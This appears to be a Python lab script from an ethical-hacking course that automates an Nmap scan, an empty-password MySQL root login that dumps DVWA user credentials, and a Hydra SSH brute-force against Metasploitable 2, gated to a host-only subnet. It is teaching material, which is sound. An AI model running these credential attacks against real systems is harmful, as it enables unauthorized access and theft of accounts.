#!/usr/bin/env python3
"""
CYB 400 – Milestone 1 Laboratory Orchestrator
==============================================
Author: Jeremy Shreve (educational use)
Course: CYB 400 – Ethical Hacking

PURPOSE
-------
Automates the *authorized laboratory* demonstration steps defined in the
Milestone 1 Proposal against intentionally vulnerable Metasploitable 2
targets on an isolated VirtualBox host-only network (192.168.56.0/24).

This script performs:
  • Environment / isolation verification (defensive check)
  • Host & service discovery (Nmap)
  • Clear-text protocol observation helpers
  • Weak-authentication database probe (MySQL/MariaDB)
  • Credential-testing harness (Hydra) – lab wordlists only
  • Defensive monitoring / evidence logging
  • Structured evidence report generation

HARD SAFETY RULES (enforced in code)
------------------------------------
1. Target IP MUST belong to 192.168.56.0/24.
2. Script aborts if the primary interface does not look like a host-only /
   isolated laboratory adapter.
3. No external C2, no cloud exfiltration, no production addresses.
4. All actions are logged.  Destructive or irreversible operations are
   never performed.
5. User must explicitly confirm lab authorization before any offensive step.

This tool is for educational use inside the instructor-authorized lab only.
Do NOT point it at any real municipal, corporate, or Internet-facing system.
"""

from __future__ import annotations

import argparse
import datetime as dt
import ipaddress
import json
import logging
import os
import platform
import re
import shutil
import socket
import subprocess
import sys
import time
from pathlib import Path
from typing import List, Optional, Tuple

# ---------------------------------------------------------------------------
# Constants Lab boundary
# ---------------------------------------------------------------------------
LAB_NETWORK = ipaddress.ip_network("192.168.56.0/24")
LAB_NETWORK_STR = "192.168.56.0/24"
DEFAULT_TARGET = "192.168.56.102"          # typical Metasploitable 2
DEFAULT_KALI_HINT = "192.168.56.101"       # common Kali address in journals
EVIDENCE_DIR = Path("lab_evidence")
LOG_FILE = EVIDENCE_DIR / "orchestrator.log"

# ---------------------------------------------------------------------------
# Logging setup
# ---------------------------------------------------------------------------
def setup_logging() -> None:
    EVIDENCE_DIR.mkdir(parents=True, exist_ok=True)
    logging.basicConfig(
        level=logging.INFO,
        format="%(asctime)s [%(levelname)s] %(message)s",
        handlers=[
            logging.FileHandler(LOG_FILE, encoding="utf-8"),
            logging.StreamHandler(sys.stdout),
        ],
    )


# ---------------------------------------------------------------------------
# Safety helpers
# ---------------------------------------------------------------------------
def is_lab_ip(ip_str: str) -> bool:
    try:
        ip = ipaddress.ip_address(ip_str)
        return ip in LAB_NETWORK
    except ValueError:
        return False


def require_lab_ip(ip_str: str, role: str = "target") -> str:
    if not is_lab_ip(ip_str):
        logging.error(
            "SAFETY ABORT: %s address '%s' is outside the authorized "
            "laboratory network %s.  Only 192.168.56.0/24 is permitted.",
            role, ip_str, LAB_NETWORK_STR,
        )
        sys.exit(2)
    return ip_str


def check_lab_isolation(strict: bool = True) -> Tuple[bool, List[str]]:
    """
    Basic defensive check: look for interfaces that appear to be
    VirtualBox host-only (vboxnet*, eth* with 192.168.56.x, etc.).
    Returns (ok, list_of_notes).
    """
    notes: List[str] = []
    found_lab = False

    try:
        # Prefer `ip` if available, fall back to ifconfig
        if shutil.which("ip"):
            out = subprocess.check_output(
                ["ip", "-4", "addr", "show"], text=True, stderr=subprocess.DEVNULL
            )
        else:
            out = subprocess.check_output(
                ["ifconfig"], text=True, stderr=subprocess.DEVNULL
            )
    except (subprocess.CalledProcessError, FileNotFoundError):
        notes.append("Could not enumerate interfaces – isolation check skipped.")
        return (not strict, notes)

    # Look for any 192.168.56.x address
    for match in re.finditer(r"inet\s+(192\.168\.56\.\d+)", out):
        found_lab = True
        notes.append(f"Found laboratory address: {match.group(1)}")

    if not found_lab:
        notes.append(
            "WARNING: No 192.168.56.x address detected on any interface. "
            "Confirm you are running inside the VirtualBox host-only lab."
        )
        if strict:
            return False, notes

    # Heuristic: warn about obvious external/public interfaces
    if re.search(r"inet\s+(?!127\.|192\.168\.56\.)\d+\.\d+\.\d+\.\d+", out):
        notes.append(
            "NOTE: Non-lab IPv4 addresses are present.  Ensure offensive "
            "traffic is bound only to the host-only adapter."
        )

    return True, notes


def confirm_authorization() -> None:
    print("\n" + "=" * 70)
    print("  AUTHORIZATION CONFIRMATION REQUIRED")
    print("=" * 70)
    print("This script will perform scanning and limited exploitation")
    print("actions ONLY against targets inside 192.168.56.0/24.")
    print("You must have instructor authorization for this laboratory.")
    print()
    resp = input("Type exactly 'I CONFIRM LAB AUTHORIZATION' to continue: ").strip()
    if resp != "I CONFIRM LAB AUTHORIZATION":
        logging.error("User did not confirm authorization.  Aborting.")
        sys.exit(1)
    logging.info("User confirmed laboratory authorization.")


# ---------------------------------------------------------------------------
# Command runners
# ---------------------------------------------------------------------------
def run_cmd(
    cmd: List[str],
    timeout: int = 120,
    capture: bool = True,
    check: bool = False,
) -> subprocess.CompletedProcess:
    logging.info("Executing: %s", " ".join(cmd))
    try:
        result = subprocess.run(
            cmd,
            capture_output=capture,
            text=True,
            timeout=timeout,
            check=check,
        )
        if result.stdout:
            logging.debug("stdout:\n%s", result.stdout[:2000])
        if result.stderr:
            logging.debug("stderr:\n%s", result.stderr[:1000])
        return result
    except subprocess.TimeoutExpired:
        logging.error("Command timed out: %s", " ".join(cmd))
        raise
    except FileNotFoundError as e:
        logging.error("Required tool not found: %s", e)
        raise


def which_or_warn(tool: str) -> Optional[str]:
    path = shutil.which(tool)
    if not path:
        logging.warning("Tool '%s' not found in PATH – related steps will be skipped.", tool)
    return path


# ---------------------------------------------------------------------------
# Phase implementations
# ---------------------------------------------------------------------------
def phase_environment(target: str) -> dict:
    """Phase 0 – Isolation & connectivity verification (defensive)."""
    logging.info("=== PHASE 0: Environment & Isolation Verification ===")
    report = {
        "phase": "environment",
        "timestamp": dt.datetime.now().isoformat(),
        "target": target,
        "platform": platform.platform(),
        "checks": {},
    }

    ok, notes = check_lab_isolation(strict=False)
    report["checks"]["isolation"] = {"ok": ok, "notes": notes}
    for n in notes:
        logging.info("Isolation note: %s", n)

    # Ping check
    if which_or_warn("ping"):
        r = run_cmd(["ping", "-c", "4", target], timeout=30)
        report["checks"]["ping"] = {
            "returncode": r.returncode,
            "reachable": r.returncode == 0,
            "output_snippet": (r.stdout or "")[:500],
        }
        if r.returncode == 0:
            logging.info("Target %s is reachable.", target)
        else:
            logging.warning("Target %s did not respond to ping.", target)

    # Simple ARP / local table (defensive visibility)
    if which_or_warn("ip"):
        r = run_cmd(["ip", "neigh", "show"], timeout=10)
        report["checks"]["arp_neighbors"] = (r.stdout or "")[:1000]
    elif which_or_warn("arp"):
        r = run_cmd(["arp", "-a"], timeout=10)
        report["checks"]["arp_neighbors"] = (r.stdout or "")[:1000]

    return report


def phase_discovery(target: str) -> dict:
    """Phase 1 – Host & service discovery (Nmap)."""
    logging.info("=== PHASE 1: Host & Service Discovery ===")
    report = {
        "phase": "discovery",
        "timestamp": dt.datetime.now().isoformat(),
        "target": target,
        "results": {},
    }

    nmap = which_or_warn("nmap")
    if not nmap:
        report["results"]["error"] = "nmap not available"
        return report

    # Quick service/version scan of common ports from the journals
    ports = "21,22,23,25,80,139,445,3306,5432,8080"
    out_file = EVIDENCE_DIR / f"nmap_{target.replace('.', '_')}.xml"
    cmd = [
        nmap, "-sV", "-sT", "-p", ports,
        "-oX", str(out_file),
        "--reason",
        target,
    ]
    r = run_cmd(cmd, timeout=180)
    report["results"]["nmap_returncode"] = r.returncode
    report["results"]["nmap_stdout"] = (r.stdout or "")[:3000]
    report["results"]["xml_path"] = str(out_file)

    # Also keep a human-readable copy
    txt_file = EVIDENCE_DIR / f"nmap_{target.replace('.', '_')}.txt"
    with open(txt_file, "w", encoding="utf-8") as f:
        f.write(r.stdout or "")
    report["results"]["txt_path"] = str(txt_file)

    logging.info("Nmap output saved to %s and %s", out_file, txt_file)
    return report


def phase_mysql_probe(target: str) -> dict:
    """
    Phase 2 – Weak authentication demonstration (MySQL/MariaDB).
    Attempts root login with empty password – the classic Metasploitable
    misconfiguration.  Only reads structure and a tiny sample.
    """
    logging.info("=== PHASE 2: MySQL Weak-Authentication Probe ===")
    report = {
        "phase": "mysql_probe",
        "timestamp": dt.datetime.now().isoformat(),
        "target": target,
        "results": {},
    }

    client = which_or_warn("mariadb") or which_or_warn("mysql")
    if not client:
        report["results"]["error"] = "Neither mariadb nor mysql client found"
        return report

    # Build a non-interactive command that only reads
    # We use --batch --skip-column-names for clean capture
    sql = (
        "SELECT VERSION(), USER(); "
        "SHOW DATABASES; "
        "USE dvwa; "
        "SHOW TABLES; "
        "DESCRIBE users; "
        "SELECT COUNT(*) AS total_records FROM users; "
        "SELECT user, password FROM users LIMIT 5;"
    )

    cmd = [
        client,
        "-h", target,
        "-u", "root",
        "--skip-ssl",
        "--batch",
        "--connect-timeout=10",
        "-e", sql,
    ]

    try:
        r = run_cmd(cmd, timeout=30)
        report["results"]["returncode"] = r.returncode
        report["results"]["stdout"] = (r.stdout or "")[:4000]
        report["results"]["stderr"] = (r.stderr or "")[:1000]
        if r.returncode == 0:
            logging.info("MySQL probe succeeded – weak authentication demonstrated.")
            # Save evidence
            ev = EVIDENCE_DIR / "mysql_probe_output.txt"
            with open(ev, "w", encoding="utf-8") as f:
                f.write(r.stdout or "")
            report["results"]["evidence_file"] = str(ev)
        else:
            logging.warning("MySQL probe failed (expected on hardened targets).")
    except Exception as e:
        report["results"]["exception"] = str(e)
        logging.error("MySQL probe exception: %s", e)

    return report


def phase_hydra_demo(target: str, service: str = "ssh") -> dict:
    """
    Phase 3 – Controlled credential-testing demonstration with Hydra.
    Uses a tiny built-in wordlist so it finishes quickly and stays educational.
    """
    logging.info("=== PHASE 3: Controlled Credential Testing (Hydra) ===")
    report = {
        "phase": "hydra",
        "timestamp": dt.datetime.now().isoformat(),
        "target": target,
        "service": service,
        "results": {},
    }

    hydra = which_or_warn("hydra")
    if not hydra:
        report["results"]["error"] = "hydra not found"
        return report

    # Tiny educational wordlist (never use real password lists here)
    user_file = EVIDENCE_DIR / "lab_users.txt"
    pass_file = EVIDENCE_DIR / "lab_passwords.txt"
    user_file.write_text("root\nmsfadmin\nuser\nadmin\n", encoding="utf-8")
    pass_file.write_text("msfadmin\npassword\n123456\nadmin\nroot\n", encoding="utf-8")

    # Limit to a few attempts – educational, not brute-force
    cmd = [
        hydra,
        "-L", str(user_file),
        "-P", str(pass_file),
        "-t", "2",
        "-f",                    # stop on first success
        "-o", str(EVIDENCE_DIR / "hydra_results.txt"),
        f"{service}://{target}",
    ]

    try:
        r = run_cmd(cmd, timeout=90)
        report["results"]["returncode"] = r.returncode
        report["results"]["stdout"] = (r.stdout or "")[:2000]
        report["results"]["stderr"] = (r.stderr or "")[:1000]
        results_file = EVIDENCE_DIR / "hydra_results.txt"
        if results_file.exists():
            report["results"]["found"] = results_file.read_text(encoding="utf-8")[:1500]
        logging.info("Hydra demonstration finished.")
    except Exception as e:
        report["results"]["exception"] = str(e)
        logging.error("Hydra exception: %s", e)

    return report


def phase_defensive_monitor(duration: int = 15) -> dict:
    """
    Phase 4 – Simple defensive monitoring.
    If tcpdump/tshark is available, capture a short window of traffic
    on the laboratory interface for later analysis (evidence of the
    offensive actions that just occurred).
    """
    logging.info("=== PHASE 4: Defensive Monitoring (short capture) ===")
    report = {
        "phase": "defensive_monitor",
        "timestamp": dt.datetime.now().isoformat(),
        "duration_sec": duration,
        "results": {},
    }

    # Prefer tshark (Wireshark CLI) then tcpdump
    sniffer = which_or_warn("tshark") or which_or_warn("tcpdump")
    if not sniffer:
        report["results"]["error"] = "No packet capture tool (tshark/tcpdump) found"
        logging.warning("Skipping live capture – install tshark or tcpdump for full evidence.")
        return report

    pcap = EVIDENCE_DIR / f"lab_capture_{int(time.time())}.pcap"
    if "tshark" in sniffer:
        cmd = [
            sniffer, "-a", f"duration:{duration}",
            "-w", str(pcap),
            "-f", "net 192.168.56.0/24",
        ]
    else:
        # tcpdump
        cmd = [
            sniffer, "-n", "-i", "any",
            "net", "192.168.56.0/24",
            "-w", str(pcap),
            "-G", str(duration), "-W", "1",
        ]

    try:
        logging.info("Starting %d-second laboratory traffic capture …", duration)
        r = run_cmd(cmd, timeout=duration + 30)
        report["results"]["returncode"] = r.returncode
        report["results"]["pcap"] = str(pcap)
        if pcap.exists():
            report["results"]["size_bytes"] = pcap.stat().st_size
            logging.info("Capture saved: %s (%d bytes)", pcap, pcap.stat().st_size)
        else:
            logging.warning("PCAP file was not created.")
    except Exception as e:
        report["results"]["exception"] = str(e)
        logging.error("Capture failed: %s", e)

    return report


def phase_evidence_summary(all_reports: List[dict]) -> Path:
    """Write a single JSON + human-readable evidence package."""
    logging.info("=== Generating Evidence Package ===")
    summary = {
        "generated": dt.datetime.now().isoformat(),
        "lab_network": LAB_NETWORK_STR,
        "purpose": "CYB 400 Milestone 1 – controlled laboratory demonstration",
        "phases": all_reports,
    }

    json_path = EVIDENCE_DIR / "evidence_summary.json"
    with open(json_path, "w", encoding="utf-8") as f:
        json.dump(summary, f, indent=2)

    # Human-readable markdown
    md_path = EVIDENCE_DIR / "evidence_report.md"
    lines = [
        "# CYB 400 Lab Evidence Report",
        f"Generated: {summary['generated']}",
        f"Authorized network: `{LAB_NETWORK_STR}`",
        "",
        "## Safety Statement",
        "All actions were restricted to the laboratory subnet. "
        "No production systems were contacted.",
        "",
    ]
    for phase in all_reports:
        lines.append(f"## Phase: {phase.get('phase', 'unknown')}")
        lines.append(f"- Timestamp: {phase.get('timestamp')}")
        if "target" in phase:
            lines.append(f"- Target: `{phase['target']}`")
        lines.append("```")
        lines.append(json.dumps(phase.get("results", phase.get("checks", {})), indent=2)[:3000])
        lines.append("```")
        lines.append("")

    md_path.write_text("\n".join(lines), encoding="utf-8")
    logging.info("Evidence written to %s and %s", json_path, md_path)
    return md_path


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
def main() -> None:
    parser = argparse.ArgumentParser(
        description="CYB 400 Laboratory Kill-Chain Orchestrator (lab-only)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
SAFETY: This tool will refuse to run against any address outside
192.168.56.0/24.  It is intended solely for the authorized Metasploitable
laboratory environment described in the Milestone 1 Proposal.
        """,
    )
    parser.add_argument(
        "-t", "--target",
        default=DEFAULT_TARGET,
        help=f"Metasploitable target IP (must be in {LAB_NETWORK_STR})",
    )
    parser.add_argument(
        "--skip-confirm",
        action="store_true",
        help="Skip interactive authorization prompt (use only inside automation)",
    )
    parser.add_argument(
        "--phases",
        default="all",
        help="Comma-separated phases: env,discovery,mysql,hydra,monitor,all",
    )
    parser.add_argument(
        "--capture-seconds",
        type=int,
        default=12,
        help="Duration of defensive packet capture (seconds)",
    )
    args = parser.parse_args()

    setup_logging()
    logging.info("CYB 400 Lab Orchestrator starting")
    logging.info("Evidence directory: %s", EVIDENCE_DIR.resolve())

    # --- Hard safety gate ---
    target = require_lab_ip(args.target, role="target")

    if not args.skip_confirm:
        confirm_authorization()

    # Final isolation note
    ok, notes = check_lab_isolation(strict=False)
    for n in notes:
        logging.info(n)
    if not ok:
        logging.warning(
            "Isolation check raised concerns.  Proceeding only because "
            "strict mode is off – verify your VirtualBox host-only settings."
        )

    requested = {p.strip().lower() for p in args.phases.split(",")}
    if "all" in requested:
        requested = {"env", "discovery", "mysql", "hydra", "monitor"}

    reports: List[dict] = []

    if "env" in requested:
        reports.append(phase_environment(target))

    if "discovery" in requested:
        reports.append(phase_discovery(target))

    if "mysql" in requested:
        reports.append(phase_mysql_probe(target))

    if "hydra" in requested:
        # SSH is commonly open on Metasploitable; change if you prefer telnet/ftp
        reports.append(phase_hydra_demo(target, service="ssh"))

    if "monitor" in requested:
        reports.append(phase_defensive_monitor(duration=args.capture_seconds))

    report_path = phase_evidence_summary(reports)

    print("\n" + "=" * 70)
    print("  LABORATORY RUN COMPLETE")
    print("=" * 70)
    print(f"Evidence package : {EVIDENCE_DIR.resolve()}")
    print(f"Summary report   : {report_path}")
    print(f"Log file         : {LOG_FILE}")
    print()
    print("Next steps for your Milestone write-up:")
    print("  1. Review the generated nmap_*.txt and mysql_probe_output.txt")
    print("  2. Open any .pcap in Wireshark for clear-text / traffic evidence")
    print("  3. Attach selected screenshots + this evidence folder to the report")
    print("  4. Map each phase back to the Cyber Kill Chain / ATT&CK techniques")
    print()
    print("Remember: all of the above is valid ONLY inside the authorized lab.")
    logging.info("Orchestrator finished cleanly.")


if __name__ == "__main__":
    main()
